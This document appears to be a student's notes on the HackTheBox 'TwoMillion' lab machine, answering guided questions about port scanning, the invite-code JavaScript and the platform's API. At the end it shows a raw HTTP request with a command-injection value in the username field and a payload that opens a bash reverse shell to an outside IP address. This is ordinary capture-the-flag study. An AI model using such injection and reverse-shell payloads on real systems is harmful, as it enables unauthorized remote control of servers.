Machine Info:
```
TwoMillion is an Easy difficulty Linux box that was released to celebrate reaching 2 million users on HackTheBox. The box features an old version of the HackTheBox platform that includes the old hackable invite code. After hacking the invite code an account can be created on the platform. The account can be used to enumerate various API endpoints, one of which can be used to elevate the user to an Administrator. With administrative access the user can perform a command injection in the admin VPN generation endpoint thus gaining a system shell. An .env file is found to contain database credentials and owed to password re-use the attackers can login as user admin on the box. The system kernel is found to be outdated and CVE-2023-0386 can be used to gain a root shell.
```

```
How many TCP ports are open?

sudo nmap -sV target
```

```
What is the name of the JavaScript file loaded by the `/invite` page that has to do with invite codes?

nviteapi.min.js
```

```
What JavaScript function on the invite page returns the first hint about how to get an invite code? Don't include () in the answer.

makeInviteCode
```

##### 
![[Pasted image 20261114042441.png]]
Needed to craft this request first.
![[Pasted image 20261114042627.png]]
Then this request from our previous response.
```
base64
```

##### 5
/api/v1/user/vpn/generate

#### 6
/generate

#### 7
How many API endpoints are there under `/api/v1/admin`?
![[Pasted image 20261114044825.png]]

#### 8
![[Pasted image 20261114054130.png]]
seems weird
![[Pasted image 20261114055141.png]]



```
POST /api/v1/admin/vpn/generate HTTP/1.1
Host: 2million.htb
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Accept: text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
DNT: 1
Connection: keep-alive
Content-Type: application/json
Cookie: PHPSESSID=3l3t7mc6rotvogq9tffdaqlall
Upgrade-Insecure-Requests: 1
Priority: u=0, i
Content-Length: 39

{
 "username": "eighty; id #"}




```

```
{
  "username" :"eighty; bash -c 'bash -i >& /dev/tcp/10.10.15.191/4444 0>&1'; #"
}
```


